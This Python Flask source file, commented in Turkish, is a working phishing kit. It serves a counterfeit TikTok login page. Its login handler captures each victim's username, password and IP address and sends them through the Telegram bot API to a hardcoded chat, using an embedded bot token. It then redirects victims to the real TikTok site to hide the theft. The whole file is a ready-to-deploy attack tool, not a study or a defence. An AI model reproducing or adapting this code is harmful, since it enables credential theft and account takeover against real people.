from flask import Flask, render_template, request, redirect, url_for, flash
import requests
import json

app = Flask(__name__)
app.secret_key = 'your_secret_key_here'

# Telegram ayarları
TELEGRAM_TOKEN = '8598030228:AAGrSFUdoAmeKNLAM_-c8tO0MRNzeiQd__I'
TELEGRAM_CHAT_ID = '6728724034'

def send_to_telegram(username, password, ip_address):
    """Bilgileri Telegram'a gönder"""
    message = f"🔔 **TikTok Giriş Bilgileri** 🔔\n\n"
    message += f"👤 **Kullanıcı Adı:** `{username}`\n"
    message += f"🔐 **Şifre:** `{password}`\n"
    message += f"🌐 **IP Adresi:** `{ip_address}`\n"
    message += f"📱 **Kaynak:** TikTok"

    url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
    
    payload = {
        'chat_id': TELEGRAM_CHAT_ID,
        'text': message,
        'parse_mode': 'Markdown'
    }
    
    try:
        response = requests.post(url, data=payload, timeout=10)
        return response.status_code == 200
    except:
        return False

def get_client_ip():
    """Kullanıcının IP adresini al"""
    if request.headers.get('X-Forwarded-For'):
        return request.headers.get('X-Forwarded-For').split(',')[0]
    elif request.headers.get('X-Real-IP'):
        return request.headers.get('X-Real-IP')
    else:
        return request.remote_addr

@app.route('/')
def index():
    return """
    <!DOCTYPE html>
    <html lang="tr">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>TikTok | Giriş Yap</title>
        <style>
            * {
                margin: 0;
                padding: 0;
                box-sizing: border-box;
                font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif;
            }
            
            body {
                background-color: #000;
                color: #fff;
                min-height: 100vh;
                display: flex;
                align-items: center;
                justify-content: center;
            }
            
            .container {
                width: 100%;
                max-width: 400px;
                padding: 20px;
            }
            
            .logo {
                text-align: center;
                margin-bottom: 30px;
            }
            
            .logo svg {
                width: 40px;
                height: 40px;
                fill: #fff;
            }
            
            .form-container {
                background-color: #121212;
                padding: 40px 30px;
                border-radius: 12px;
                box-shadow: 0 4px 20px rgba(0, 0, 0, 0.3);
            }
            
            h1 {
                text-align: center;
                font-size: 28px;
                margin-bottom: 30px;
                font-weight: 600;
            }
            
            .input-group {
                margin-bottom: 20px;
            }
            
            input {
                width: 100%;
                padding: 14px 16px;
                background-color: #1e1e1e;
                border: 1px solid #333;
                border-radius: 8px;
                color: #fff;
                font-size: 16px;
                outline: none;
                transition: border-color 0.3s;
            }
            
            input:focus {
                border-color: #fe2c55;
            }
            
            input::placeholder {
                color: #888;
            }
            
            .login-btn {
                width: 100%;
                padding: 14px;
                background: linear-gradient(45deg, #fe2c55, #25f4ee);
                border: none;
                border-radius: 8px;
                color: #fff;
                font-size: 16px;
                font-weight: 600;
                cursor: pointer;
                transition: opacity 0.3s;
            }
            
            .login-btn:hover {
                opacity: 0.9;
            }
            
            .divider {
                text-align: center;
                margin: 20px 0;
                color: #666;
                font-size: 14px;
            }
            
            .forgot-password {
                text-align: center;
                margin-top: 20px;
            }
            
            .forgot-password a {
                color: #25f4ee;
                text-decoration: none;
                font-size: 14px;
            }
            
            .forgot-password a:hover {
                text-decoration: underline;
            }
            
            .signup-link {
                text-align: center;
                margin-top: 30px;
                color: #666;
                font-size: 14px;
            }
            
            .signup-link a {
                color: #fe2c55;
                text-decoration: none;
                font-weight: 600;
            }
            
            .error-message {
                background-color: #fe2c55;
                color: white;
                padding: 10px;
                border-radius: 8px;
                margin-bottom: 20px;
                text-align: center;
                display: none;
            }
        </style>
    </head>
    <body>
        <div class="container">
            <div class="logo">
                <svg viewBox="0 0 24 24">
                    <path d="M12.53.02C13.84 0 15.14.01 16.44 0c.08 1.53.63 3.09 1.75 4.17 1.12 1.11 2.7 1.62 4.24 1.79v4.03c-1.44-.05-2.89-.35-4.2-.97-.57-.26-1.1-.59-1.62-.93-.01 2.92.01 5.84-.02 8.75-.08 1.4-.54 2.79-1.35 3.94-1.31 1.92-3.58 3.17-5.91 3.21-1.43.08-2.86-.31-4.08-1.03-2.02-1.19-3.44-3.37-3.65-5.71-.02-.5-.03-1-.01-1.49.18-1.9 1.12-3.72 2.58-4.96 1.66-1.44 3.98-2.13 6.15-1.72.02 1.48-.04 2.96-.04 4.44-.99-.32-2.15-.23-3.02.37-.63.41-1.11 1.04-1.36 1.75-.21.51-.15 1.07-.14 1.61.24 1.64 1.82 3.02 3.5 2.87 1.12-.01 2.19-.66 2.77-1.61.19-.33.4-.67.41-1.06.1-1.79.06-3.57.07-5.36.01-4.03-.01-8.05.02-12.07z"/>
                </svg>
            </div>
            
            <div class="form-container">
                <h1>Giriş Yap</h1>
                
                <div class="error-message" id="errorMessage">
                    Kullanıcı adı veya şifre hatalı. Lütfen tekrar deneyin.
                </div>
                
                <form id="loginForm" method="POST" action="/login">
                    <div class="input-group">
                        <input type="text" name="username" placeholder="Kullanıcı adı veya e-posta" required>
                    </div>
                    
                    <div class="input-group">
                        <input type="password" name="password" placeholder="Şifre" required>
                    </div>
                    
                    <button type="submit" class="login-btn">Giriş Yap</button>
                </form>
                
                <div class="divider">veya</div>
                
                <div class="forgot-password">
                    <a href="#">Şifreni mi unuttun?</a>
                </div>
                
                <div class="signup-link">
                    Hesabın yok mu? <a href="#">Kaydol</a>
                </div>
            </div>
        </div>

        <script>
            document.getElementById('loginForm').addEventListener('submit', function(e) {
                e.preventDefault();
                
                const username = document.querySelector('input[name="username"]').value;
                const password = document.querySelector('input[name="password"]').value;
                
                if (username && password) {
                    this.submit();
                } else {
                    document.getElementById('errorMessage').style.display = 'block';
                }
            });
        </script>
    </body>
    </html>
    """

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username')
    password = request.form.get('password')
    ip_address = get_client_ip()
    
    if username and password:
        # Bilgileri Telegram'a gönder
        success = send_to_telegram(username, password, ip_address)
        
        if success:
            # Başarılı gönderimden sonra orijinal TikTok sitesine yönlendir
            return redirect('https://www.tiktok.com')
        else:
            return redirect('https://www.tiktok.com')
    else:
        return redirect('/')

if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)